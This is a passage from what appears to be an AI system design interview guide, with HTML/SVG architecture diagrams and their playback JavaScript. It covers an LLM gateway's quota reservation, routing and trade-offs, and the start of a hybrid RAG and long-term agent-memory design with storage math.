          <text class="dd-txt-ink" x="464" y="1109" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">ClickHouse + CloudWatch EMF</text>
          <text class="dd-txt-muted" x="464" y="1127" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Real-Time Analytics and Alerts</text>
          <rect class="dd-mask" x="632" y="1072" width="212" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-store" x="632" y="1072" width="212" height="68" rx="6" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
          <rect class="dd-tag-muted" x="640" y="1078" width="32" height="12" rx="2" fill="transparent" stroke="rgba(79,93,117,0.45)" stroke-width="0.8"/>
          <text class="dd-txt-muted" x="656" y="1087" fill="#4f5d75" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">WORK</text>
          <text class="dd-txt-ink" x="738" y="1109" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">FinOps Settlement Worker</text>
          <text class="dd-txt-muted" x="738" y="1127" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Double-Entry Tenant Ledger</text>
        </g>
        <line class="dd-rule" x1="40" y1="1172" x2="1168" y2="1172" stroke="rgba(45,49,66,0.10)" stroke-width="0.8"/>
        <text class="dd-txt-muted" x="40" y="1188" fill="#4f5d75" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" letter-spacing="0.16em">LEGEND</text>
        <rect class="dd-box-backend" x="40" y="1200" width="14" height="10" rx="2" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
        <text class="dd-txt-muted" x="60" y="1208" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Service / step</text>
        <rect class="dd-box-security" x="155" y="1200" width="14" height="10" rx="2" fill="rgba(191,69,32,0.05)" stroke="rgba(191,69,32,0.50)" stroke-width="1" stroke-dasharray="4,4"/>
        <text class="dd-txt-muted" x="175" y="1208" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Security / policy</text>
        <rect class="dd-box-store" x="285" y="1200" width="14" height="10" rx="2" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
        <text class="dd-txt-muted" x="305" y="1208" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Store / state</text>
        <rect class="dd-box-focal" x="395" y="1200" width="14" height="10" rx="2" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
        <text class="dd-txt-muted" x="415" y="1208" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Focal / primary</text>
      </svg>
    </div>
    <div data-motion-controls role="group" aria-label="Diagram playback controls">
      <button type="button" data-motion-action="prev">Previous</button>
      <button type="button" data-motion-action="play" aria-pressed="false">Play</button>
      <button type="button" data-motion-action="pause" aria-pressed="true">Pause</button>
      <button type="button" data-motion-action="next">Next</button>
      <button type="button" data-motion-action="replay">Replay</button>
      <span class="keyboard-help">←/→ step · Space play/pause · R replay</span>
      <span data-motion-status-visible aria-hidden="true">Step <span data-motion-step-label>6</span> of 6</span>
    </div>
    <p class="sr-only" data-motion-status role="status" aria-live="polite" aria-atomic="true"></p>
    <noscript><p>Animation controls require JavaScript. The complete final diagram is shown above.</p></noscript>
  </main>
  <script data-diagram-controls>
    (() => {
      const params = new URLSearchParams(location.search);
      const staticOverride = params.get('motion') === 'static' || document.documentElement.dataset.motion === 'static';
      const requestedStep = params.get('step');
      const reduce = matchMedia('(prefers-reduced-motion: reduce)');
      document.fonts.ready.then(() => { document.documentElement.dataset.fontsReady = 'true'; });

      document.querySelectorAll('[data-motion-root]').forEach((root) => {
        const count = Number(root.dataset.stepCount);
        const hold = parseFloat(getComputedStyle(root).getPropertyValue('--motion-hold')) || 720;
        const parsedStep = requestedStep !== null && /^\d+$/.test(requestedStep) ? Number(requestedStep) : null;
        const exactStep = params.get('motion') === 'step' && Number.isSafeInteger(parsedStep) && parsedStep >= 0 && parsedStep <= count ? parsedStep : null;
        const items = [...root.querySelectorAll('[data-motion-item]')];
        const labels = Array.from({ length: count + 1 }, (_, index) => index === 0
          ? 'Ready'
          : items.filter((item) => !item.hasAttribute('data-motion-decorative') && Number(item.dataset.step) === index)
              .map((item) => item.getAttribute('aria-label')).join('; '));
        const controls = root.querySelector('[data-motion-controls]');
        const status = root.querySelector('[data-motion-status]');
        const visibleStep = root.querySelector('[data-motion-step-label]');
        let step = count;
        let timer = 0;
        let playing = false;
        let stepBeforeReduce = 0;
        let resumeAfterReduce = root.dataset.motionMode === 'reveal';

        const buttons = (action) => controls.querySelector(`[data-motion-action="${action}"]`);
        const clearClock = () => { window.clearTimeout(timer); timer = 0; };
        const announce = () => { status.textContent = `Step ${step} of ${count}: ${labels[step] || 'Complete'}`; };
        const setControlsAvailable = (available) => {
          controls.hidden = !available;
          controls.setAttribute('aria-hidden', String(!available));
          controls.dataset.playbackDisabled = String(!available);
          controls.querySelectorAll('button').forEach((control) => { control.disabled = !available; });
        };

        function render(next, userInitiated = false) {
          step = Math.max(0, Math.min(count, next));
          root.dataset.stepCurrent = String(step);
          root.dataset.frame = step === count ? 'end' : step === 0 ? 'start' : 'step';
          items.forEach((item) => {
            const itemStep = Number(item.dataset.step);
            item.classList.toggle('is-visible', itemStep <= step);
            item.classList.toggle('is-current', itemStep === step);
          });
          if (visibleStep) visibleStep.textContent = String(step);
          const unavailable = controls.dataset.playbackDisabled === 'true';
          buttons('prev').disabled = unavailable || step === 0;
          buttons('next').disabled = unavailable || step === count;
          if (userInitiated) announce();
        }

        function pause(userInitiated = false) {
          clearClock();
          playing = false;
          root.classList.remove('is-playing');
          buttons('play').setAttribute('aria-pressed', 'false');
          buttons('pause').setAttribute('aria-pressed', 'true');
          if (userInitiated) status.textContent = `Paused at step ${step} of ${count}`;
        }

        function finish() {
          pause(false);
          root.dataset.frame = 'end';
          status.textContent = `Complete · step ${count} of ${count}`;
        }

        function tick() {
          if (!playing) return;
          if (step >= count) { finish(); return; }
          render(step + 1, false);
          if (step >= count) { finish(); return; }
          timer = window.setTimeout(tick, hold);
        }

        function play(fromStart = false, userInitiated = false) {
          clearClock();
          if (fromStart || step >= count) render(0, userInitiated);
          playing = true;
          root.classList.add('is-playing');
          buttons('play').setAttribute('aria-pressed', 'true');
          buttons('pause').setAttribute('aria-pressed', 'false');
          timer = window.setTimeout(tick, hold);
        }

        controls.addEventListener('click', (event) => {
          const button = event.target.closest('[data-motion-action]');
          if (!button) return;
          const action = button.dataset.motionAction;
          if (action === 'play') play(false, true);
          if (action === 'pause') pause(true);
          if (action === 'replay') play(true, true);
          if (action === 'prev') { pause(false); render(step - 1, true); }
          if (action === 'next') { pause(false); render(step + 1, true); }
        });

        root.addEventListener('keydown', (event) => {
          if (event.target.matches('input, textarea, select, a[href]')) return;
          const keys = { ArrowLeft: step - 1, ArrowRight: step + 1, Home: 0, End: count };
          if (event.code === 'Space' && !event.target.closest('button')) {
            event.preventDefault();
            playing ? pause(true) : play(false, true);
            return;
          }
          if (!event.ctrlKey && !event.metaKey && !event.altKey && event.key.toLowerCase() === 'r') {
            event.preventDefault();
            play(true, true);
            return;
          }
          if (!(event.key in keys)) return;
          event.preventDefault();
          pause(false);
          render(keys[event.key], true);
        });

        document.addEventListener('visibilitychange', () => {
          if (document.visibilityState === 'hidden' && playing) pause(false);
        });
        reduce.addEventListener('change', (event) => {
          if (event.matches && root.dataset.motionState !== 'reduced') {
            stepBeforeReduce = step;
            resumeAfterReduce = playing;
          }
          pause(false);
          if (event.matches) {
            setControlsAvailable(false);
            render(count, false);
            root.dataset.frame = 'static';
            root.dataset.motionState = 'reduced';
            status.textContent = 'Reduced motion · complete static frame · playback controls unavailable';
          } else if (staticOverride || root.dataset.motionMode === 'none') {
            setControlsAvailable(false);
            render(count, false);
            root.dataset.frame = 'static';
            root.dataset.motionState = 'static';
            status.textContent = 'Static frame · complete diagram · playback controls unavailable';
          } else {
            delete root.dataset.motionState;
            if (exactStep !== null) {
              setControlsAvailable(false);
              render(exactStep, false);
              root.dataset.frame = 'step';
              root.dataset.motionState = 'test';
              status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
            } else {
              setControlsAvailable(true);
              render(stepBeforeReduce, false);
              status.textContent = `Ready · step ${step} of ${count}`;
              if (resumeAfterReduce && root.dataset.motionMode === 'reveal') {
                play(false, false);
              }
            }
            resumeAfterReduce = false;
          }
        });

        if (staticOverride) {
          document.documentElement.dataset.motion = 'static';
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = 'static';
          status.textContent = 'Static frame · complete diagram · playback controls unavailable';
        } else if (reduce.matches || root.dataset.motionMode === 'none') {
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = reduce.matches ? 'reduced' : 'static';
          status.textContent = reduce.matches
            ? 'Reduced motion · complete static frame · playback controls unavailable'
            : 'Static frame · complete diagram · playback controls unavailable';
        } else if (exactStep !== null) {
          document.documentElement.dataset.motion = 'step';
          pause(false);
          setControlsAvailable(false);
          render(exactStep, false);
          root.dataset.frame = 'step';
          root.dataset.motionState = 'test';
          status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
        } else if (root.dataset.motionMode === 'reveal') {
          setControlsAvailable(true);
          render(0, false);
          play(false, false);
        } else {
          pause(false);
          setControlsAvailable(true);
          render(0, false);
          status.textContent = `Ready · step 0 of ${count}`;
        }
        root.classList.add('motion-ready');
      });
    })();
  </script>
</body>
</html>
```

### 4. Staff Deep-Dives

1. **Strict Data-Plane / Control-Plane Decoupling (<8ms p99 Overhead)**:
   - The Data Plane **never queries PostgreSQL** on the request path. API key hashes (SHA-256), tenant RBAC rules, model routing weights, and `inference_geo` compliance pins are compiled into immutable versioned snapshots pushed via Redis Pub/Sub + S3 fallback into each proxy pod's in-process memory (`atomic.Pointer` swap in Go), achieving **$< 0.1\text{ ms}$ auth & route lookup**.
2. **Two-Phase Token & Dollar Quota Reservation (`Freeze -> Stream -> Settle`)**:
   - Checking a tenant's balance *only* before starting a request allows an attacker to fire 1,000 parallel `max_tokens=64000` requests simultaneously and overdraft their USD 100 budget by USD 50,000.
   - **Solution**: Execute one atomic **Redis Lua script** before forwarding upstream:
     - Compute worst-case cost `reserve_usd = (est_input * price_in) + (capped_max_tokens * price_out)`.
     - Verify both hierarchical rate limits (Org TPM/RPM and Workspace TPM/RPM) AND `available_balance >= reserve_usd`, decrementing `available_balance` atomically with a 5-minute orphan lease TTL.
     - Upon stream completion (or mid-stream disconnect), asynchronously execute `Settle`: refund `reserve_usd - actual_usd` (including exact `cache_read_input_tokens` discounts) and emit an immutable event to Kafka.
3. **Prefix-Hash Sticky Routing & Health-Aware Fallback Cascades**:
   - Self-hosted vLLM/SGLang clusters and regional cloud endpoints cache KV blocks by prompt prefix. Random round-robin scatters identical system prompts across all replicas, thrashing GPU HBM caches.
   - Route via **Bounded-Load Consistent Hashing** keyed on `Hash(tenant_id + model_id + first_2048_bytes_of_tools_and_system)`. If the primary replica/provider exceeds queue depth or its **EWMA health score** degrades (429 spike, 529 overloaded, or p95 TTFT $> 2.5\text{ s}$), spill over deterministically to the secondary ring slot or secondary cloud (`Anthropic API -> Bedrock Mantle`), stripping incompatible beta flags automatically when crossing provider boundaries.

### 5. Key Trade-Offs
| Decision | Chosen Approach | Rejected Alternative | Why It Wins at Staff Bar |
| :--- | :--- | :--- | :--- |
| **Quota Enforcement** | **Two-phase atomic Redis Lua reservation** | Post-hoc async Kafka usage counting | Post-hoc counting permits massive parallel wallet-draining attacks before Kafka consumers lag-catch-up |
| **Hot-Path Config** | **In-memory RCU snapshot synced via Pub/Sub** | Per-request Redis/Postgres key lookup | Saves 1.5–4 ms network RTT per call and allows Gateway to keep serving if Control Plane DB restarts |
| **Semantic Cache** | **Disabled by default for tool/agent traffic; opt-in exact/prefix cache only** | Global vector-similarity semantic caching | Cosine similarity $0.96$ confuses `"Transfer USD 500 to Alice"` with `"Transfer USD 500 to Alex"`—catastrophic in enterprise actions |

---

## Design 3: Production Hybrid RAG + Long-Term Agent Memory

### 1. Problem & SLOs
Design a multi-tenant Enterprise Knowledge & Long-Term Agent Memory engine indexing **100M documents (1B chunks)** from Confluence, Slack, PDF specs, and Jira, plus persistent cross-session episodic/semantic memory for autonomous agents.
- **SLOs**: Retrieval + reranking p95 latency $< 140\text{ ms}$; **100% ACL enforcement** with $< 60\text{ s}$ permission revocation lag; citation provenance down to exact PDF page / char span; zero hallucinated stale memory poisoning.

### 2. Storage & Index Capacity Math
- **1 Billion Chunks at $d = 1024$ Dimensions**:
  - Uncompressed FP32 vectors: $10^9 \times 1024 \times 4\text{ B} = 4.096\text{ TB}$ (plus HNSW graph links $\times 1.5 \approx 6.1\text{ TB}$ DRAM—prohibitively expensive!).
  - **Staff Optimization (Scalar Int8 / Binary Quantization + DiskANN/NVMe)**:
    - Binary quantized vectors in RAM for initial fast graph traversal: $10^9 \times (1024 / 8)\text{ B} = 128\text{ GB}$ RAM!
    - Full FP16 vectors + chunk metadata stored on local NVMe SSD via DiskANN / `pgvectorscale` / Qdrant mmap for exact rescoring ($2\text{ TB}$ NVMe costs ~90% less than $6\text{ TB}$ DRAM while holding p95 $< 25\text{ ms}$).

### 3. Architecture Topology

```html preview title="Architecture Topology"
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Architecture Topology</title>
  <link href="https://fonts.googleapis.com/css2?family=Instrument+Serif:ital@0;1&family=Geist:wght@400;500;600&family=Geist+Mono:wght@400;500;600&family=Noto+Serif:ital@0;1&family=Noto+Sans+KR:wght@400;500;600&family=Noto+Serif+KR:wght@400&family=Noto+Sans+TC:wght@400;500;600&family=Noto+Serif+TC:wght@400&display=swap" rel="stylesheet">
  <style>
    *, *::before, *::after { box-sizing: border-box; }
    :root {
      color-scheme: light;
      --color-paper: #f5f5f5;
      --color-paper-2: #ececec;
      --color-card: #ffffff;
      --color-ink: #2d3142;
      --color-muted: #4f5d75;
      --color-soft: #5a6580;
      --color-rule: rgba(45,49,66,0.12);
      --color-rule-solid: #bfc0c0;
      --color-accent: #bf4520;
      --color-accent-tint: rgba(191,69,32,0.08);
      --color-link: #2e5aa8;
      --font-sans: 'Geist', system-ui, sans-serif;
      --font-sans-cjk: 'Geist', 'PingFang SC', 'Noto Sans SC', 'Noto Sans TC', 'Microsoft YaHei', sans-serif;
      --font-serif: 'Instrument Serif', 'Noto Serif', 'Noto Serif KR', 'Noto Serif TC', 'PingFang SC', serif;
      --font-mono: 'Geist Mono', ui-monospace, monospace;
      --motion-fast: 160ms;
      --motion-step: 420ms;
      --motion-hold: 560ms;
      --motion-total: 4480ms;
      --motion-ease: cubic-bezier(.2,.8,.2,1);
    }
    :root[data-theme="dark"] {
      color-scheme: dark;
      --color-paper: #2d3142;
      --color-paper-2: #393e53;
      --color-card: #393e53;
      --color-ink: #f5f5f5;
      --color-muted: #bfc0c0;
      --color-soft: #949eb2;
      --color-rule: rgba(245,245,245,0.12);
      --color-rule-solid: rgba(191,192,192,0.25);
      --color-accent: #f08a59;
      --color-accent-tint: rgba(240,138,89,0.12);
      --color-link: #739fdf;
    }
    @media (prefers-color-scheme: dark) {
      :root:not([data-theme="light"]) {
        color-scheme: dark;
        --color-paper: #2d3142;
        --color-paper-2: #393e53;
        --color-card: #393e53;
        --color-ink: #f5f5f5;
        --color-muted: #bfc0c0;
        --color-soft: #949eb2;
        --color-rule: rgba(245,245,245,0.12);
        --color-rule-solid: rgba(191,192,192,0.25);
        --color-accent: #f08a59;
        --color-accent-tint: rgba(240,138,89,0.12);
        --color-link: #739fdf;
      }
    }
    :root[data-theme="dark"] .dd-bg,
    :root[data-theme="dark"] .dd-mask { fill: #2d3142; }
    :root[data-theme="dark"] .dd-dot { fill: rgba(245,245,245,0.10); }
    :root[data-theme="dark"] .dd-zone { fill: rgba(245,245,245,0.03); stroke: rgba(245,245,245,0.14); }
    :root[data-theme="dark"] .dd-box-focal { fill: rgba(240,138,89,0.12); stroke: #f08a59; }
    :root[data-theme="dark"] .dd-box-backend { fill: #393e53; stroke: #f5f5f5; }
    :root[data-theme="dark"] .dd-box-store { fill: rgba(245,245,245,0.06); stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-box-external { fill: rgba(245,245,245,0.04); stroke: rgba(245,245,245,0.32); }
    :root[data-theme="dark"] .dd-box-input { fill: rgba(191,192,192,0.10); stroke: #949eb2; }
    :root[data-theme="dark"] .dd-box-optional { fill: rgba(245,245,245,0.03); stroke: rgba(245,245,245,0.26); }
    :root[data-theme="dark"] .dd-box-security { fill: rgba(240,138,89,0.07); stroke: rgba(240,138,89,0.60); }
    :root[data-theme="dark"] .dd-tag-focal { stroke: rgba(240,138,89,0.55); }
    :root[data-theme="dark"] .dd-tag-ink { stroke: rgba(245,245,245,0.38); }
    :root[data-theme="dark"] .dd-tag-muted { stroke: rgba(191,192,192,0.45); }
    :root[data-theme="dark"] .dd-tag-soft { stroke: rgba(148,158,178,0.45); }
    :root[data-theme="dark"] .dd-txt-ink { fill: #f5f5f5; }
    :root[data-theme="dark"] .dd-txt-muted { fill: #bfc0c0; }
    :root[data-theme="dark"] .dd-txt-soft { fill: #949eb2; }
    :root[data-theme="dark"] .dd-txt-accent { fill: #f08a59; }
    :root[data-theme="dark"] .dd-txt-link { fill: #739fdf; }
    :root[data-theme="dark"] .dd-wm-ink { fill: rgba(245,245,245,0.06); }
    :root[data-theme="dark"] .dd-wm-accent { fill: rgba(240,138,89,0.10); }
    :root[data-theme="dark"] .dd-line-muted { stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-line-soft { stroke: rgba(245,245,245,0.22); }
    :root[data-theme="dark"] .dd-line-accent { stroke: #f08a59; }
    :root[data-theme="dark"] .dd-line-link { stroke: #739fdf; }
    :root[data-theme="dark"] .dd-rule { stroke: rgba(245,245,245,0.12); }
    :root[data-theme="dark"] .dd-marker-muted { fill: #bfc0c0; }
    :root[data-theme="dark"] .dd-marker-accent { fill: #f08a59; }
    :root[data-theme="dark"] .dd-marker-link { fill: #739fdf; }
    :root[data-theme="dark"] .dd-marker-open { stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-hollow-tri { fill: #2d3142; stroke: #f5f5f5; }
    :root[data-theme="dark"] .dd-filled-dia { fill: #f5f5f5; stroke: #f5f5f5; }

    body {
      margin: 0;
      padding: 20px 24px 18px;
      color: var(--color-ink);
      background: var(--color-paper);
      font-family: var(--font-sans);
    }
    [data-motion-root] {
      width: 100%;
      max-width: 1000px;
      min-width: 0;
      margin: 0 auto;
    }
    .eyebrow {
      margin: 0 0 6px;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono); letter-spacing: 0.18em; text-transform: uppercase;
    }
    h1 {
      margin: 0 0 16px;
      font-family: var(--font-serif);
      font-size: clamp(1.35rem, 2vw + 0.6rem, 1.75rem);
      font-weight: 400;
      letter-spacing: -0.02em;
      line-height: 1.18;
      color: var(--color-ink);
    }
    .diagram-container { width: 100%; overflow-x: auto; }
    svg { display: block; width: 100%; min-width: 980px; }

    .motion-ready [data-motion-item] {
      opacity: .14;
      transform: translateY(6px);
      transform-box: fill-box;
      transform-origin: center;
      transition: opacity var(--motion-step) var(--motion-ease),
                  transform var(--motion-step) var(--motion-ease);
    }
    .motion-ready [data-motion-item].is-visible,
    .motion-ready[data-frame="end"] [data-motion-item],
    .motion-ready[data-frame="static"] [data-motion-item] {
      opacity: 1;
      transform: none;
    }
    .draw-path {
      fill: none;
      stroke: var(--color-accent);
      stroke-width: 2.4;
      stroke-dasharray: 1;
      stroke-dashoffset: 1;
      pointer-events: none;
    }
    .motion-ready .draw-path.is-visible {
      animation: draw-path var(--motion-step) linear forwards;
    }
    @keyframes draw-path { to { stroke-dashoffset: 0; } }

    [data-motion-controls] {
      display: none;
      align-items: center;
      flex-wrap: wrap;
      gap: 6px;
      margin-top: 12px;
      padding-top: 10px;
      border-top: 1px solid var(--color-rule);
    }
    .motion-ready [data-motion-controls] { display: flex; }
    [data-motion-controls][hidden] { display: none !important; }
    [data-motion-controls] button {
      min-width: 44px;
      min-height: 44px;
      padding: 6px 11px;
      border: 1px solid var(--color-rule-solid);
      border-radius: 4px;
      color: var(--color-ink);
      background: var(--color-card);
      font: 600 11.5px/1 var(--font-sans);
      cursor: pointer;
    }
    [data-motion-controls] button:hover { border-color: var(--color-accent); }
    [data-motion-controls] button:focus-visible {
      outline: 2px solid var(--color-accent);
      outline-offset: 2px;
    }
    [data-motion-controls] button:disabled { cursor: not-allowed; opacity: .42; }
    .keyboard-help {
      color: var(--color-soft);
      font: 400 10.5px/1.4 var(--font-mono);
      margin-left: 4px;
    }
    [data-motion-status-visible] {
      margin-left: auto;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono);
    }
    .sr-only {
      position: absolute;
      width: 1px;
      height: 1px;
      padding: 0;
      margin: -1px;
      overflow: hidden;
      clip: rect(0,0,0,0);
      white-space: nowrap;
      border: 0;
    }
    noscript p {
      margin: 10px 0 0;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono);
    }
    html[data-motion="static"] [data-motion-controls],
    html[data-motion="static"] [data-motion-decorative] { display: none !important; }
    html[data-motion="static"] [data-motion-item] {
      opacity: 1 !important;
      transform: none !important;
      animation: none !important;
      transition: none !important;
    }
    html[data-motion="step"] [data-motion-controls],
    html[data-motion="step"] [data-motion-decorative] { display: none !important; }
    html[data-motion="step"] [data-motion-item] {
      animation: none !important;
      transition: none !important;
    }
    @media (prefers-reduced-motion: reduce) {
      *, *::before, *::after {
        animation-duration: .001ms !important;
        animation-iteration-count: 1 !important;
        scroll-behavior: auto !important;
        transition-duration: .001ms !important;
      }
      [data-motion-item] { opacity: 1 !important; transform: none !important; }
      [data-motion-decorative] { display: none !important; }
      [data-motion-controls] { display: none !important; }
    }
    @media print {
      :root {
        color-scheme: light;
        --color-paper: #f5f5f5;
        --color-ink: #2d3142;
        --color-muted: #4f5d75;
      }
      .diagram-container { overflow-x: visible; }
      svg { min-width: 0; }
      [data-motion-controls], [data-motion-decorative] { display: none !important; }
      [data-motion-item] {
        opacity: 1 !important;
        transform: none !important;
        animation: none !important;
        transition: none !important;
      }
    }
  </style>
</head>
<body>
  <main data-motion-root data-motion-mode="reveal" data-step-count="8" data-step-current="8" data-frame="static" data-static-frame="complete">
    <p class="eyebrow">Architecture · Interviews</p>
    <h1>Architecture Topology</h1>
    <div class="diagram-container">
      <svg viewBox="0 0 980 2172" xmlns="http://www.w3.org/2000/svg" role="img" aria-labelledby="02-ai-system-design-rounds-2027-2-2-title 02-ai-system-design-rounds-2027-2-2-desc">
        <title id="02-ai-system-design-rounds-2027-2-2-title">Architecture Topology</title>
        <desc id="02-ai-system-design-rounds-2027-2-2-desc">Architecture diagram for 3. Architecture Topology illustrating relationships across Enterprise Connectors (Docs, PDFs, Slack, Git), Kafka Ingestion Stream, VLM Layout Parser + Table Extractor, Contextual Chunker (Haiku S</desc>
        <defs>
          <pattern id="02-ai-system-design-rounds-2027-2-2-dots" width="22" height="22" patternUnits="userSpaceOnUse">
            <circle class="dd-dot" cx="1" cy="1" r="0.9" fill="rgba(45,49,66,0.10)"/>
          </pattern>
          <marker id="02-ai-system-design-rounds-2027-2-2-arrow" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-muted" points="0 0, 8 3, 0 6" fill="#4f5d75"/>
          </marker>
          <marker id="02-ai-system-design-rounds-2027-2-2-arrow-accent" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-accent" points="0 0, 8 3, 0 6" fill="#bf4520"/>
          </marker>
          <marker id="02-ai-system-design-rounds-2027-2-2-arrow-link" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-link" points="0 0, 8 3, 0 6" fill="#2e5aa8"/>
          </marker>
          <marker id="02-ai-system-design-rounds-2027-2-2-arrow-open" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polyline class="dd-marker-open" points="0 0, 8 3, 0 6" fill="none" stroke="#4f5d75" stroke-width="1.2"/>
          </marker>
        </defs>
        <rect class="dd-bg" width="100%" height="100%" fill="#f5f5f5"/>
        <rect width="100%" height="100%" fill="url(#02-ai-system-design-rounds-2027-2-2-dots)" opacity="0.55"/>
        <path class="dd-line-muted" d="M 474,144 V 172 Q 474,180 482,180 H 578 Q 586,180 586,188 V 280" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-2-2-arrow)"/>
        <path class="dd-line-muted" d="M 590,344 V 376 Q 590,384 598,384 H 608 Q 616,384 616,392 V 516" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-2-2-arrow)"/>
        <path class="dd-line-muted" d="M 620,584 V 612 Q 620,620 612,620 H 476 Q 468,620 468,628 V 688" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-2-2-arrow)"/>
        <path class="dd-line-muted" d="M 480,756 V 784 Q 480,792 472,792 H 470 Q 462,792 462,800 V 860" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-2-2-arrow)"/>
        <path class="dd-line-muted" d="M 734,144 V 188 Q 734,196 742,196 H 848 Q 856,196 856,204 V 392 Q 856,400 848,400 H 622 a 6,6 0 0,0 -12,0 H 385 Q 377,400 377,408 V 516" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-2-2-arrow)"/>
        <path class="dd-line-muted" d="M 458,928 V 957 Q 458,964 451,964 H 450 Q 443,964 443,971 V 1048" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-2-2-arrow)"/>
        <path class="dd-line-accent" d="M 210,144 V 204 Q 210,212 218,212 H 338 Q 346,212 346,220 V 280" fill="none" stroke="#bf4520" stroke-width="1.4" marker-end="url(#02-ai-system-design-rounds-2027-2-2-arrow-accent)"/>
        <path class="dd-line-muted" d="M 308,348 V 416 H 303 V 516" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-2-2-arrow)"/>
        <path class="dd-line-muted" d="M 350,348 V 424 Q 350,432 358,432 H 371 a 6,6 0 0,1 12,0 H 610 a 6,6 0 0,1 12,0 H 864 Q 872,432 872,440 V 972 Q 872,980 864,980 H 513 Q 505,980 505,988 V 1048" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-2-2-arrow)"/>
        <path class="dd-line-muted" d="M 392,348 V 440 Q 392,448 400,448 H 610 a 6,6 0 0,1 12,0 H 880 Q 888,448 888,456 V 1880 Q 888,1888 880,1888 H 521 Q 513,1888 513,1896 V 1988" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-2-2-arrow)"/>
        <path class="dd-line-muted" d="M 484,1148 V 1176 Q 484,1184 492,1184 H 501 Q 509,1184 509,1192 V 1268" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-2-2-arrow)"/>
        <path class="dd-line-muted" d="M 417,1988 V 1912 Q 417,1904 409,1904 H 92 Q 84,1904 84,1896 V 1208 Q 84,1200 92,1200 H 439 Q 447,1200 447,1208 V 1268" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-2-2-arrow)"/>
        <path class="dd-line-muted" d="M 477,1336 V 1372 H 472 V 1440" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-2-2-arrow)"/>
        <path class="dd-line-muted" d="M 472,1508 V 1544 H 474 V 1612" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-2-2-arrow)"/>
        <path class="dd-line-muted" d="M 474,1680 V 1716 H 472 V 1784" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#02-ai-system-design-rounds-2027-2-2-arrow)"/>
        <path class="dd-line-muted" d="M 472,1852 V 1917 Q 472,1920 469,1920 H 468 Q 465,1920 465,1923 V 1988" fill="none" stroke="#4f5d75" stroke-width="1.1" stroke-dasharray="5,4" marker-end="url(#02-ai-system-design-rounds-2027-2-2-arrow)"/>
        <path data-motion-item data-step="1" data-motion-decorative aria-hidden="true" focusable="false" pathLength="1" class="draw-path" d="M 210,144 V 204 Q 210,212 218,212 H 338 Q 346,212 346,220 V 280"/>
        <rect class="dd-mask" x="764" y="700" width="100" height="12" rx="2" fill="#f5f5f5"/>
        <text class="dd-txt-soft" x="814" y="709" fill="#5a6580" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.06em">1. PRE-FILTERED…</text>
        <rect class="dd-mask" x="784" y="1162" width="96" height="12" rx="2" fill="#f5f5f5"/>
        <text class="dd-txt-soft" x="832" y="1171" fill="#5a6580" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.06em">2. SCOPED USER…</text>
        <rect class="dd-mask" x="480" y="1880" width="100" height="12" rx="2" fill="#f5f5f5"/>
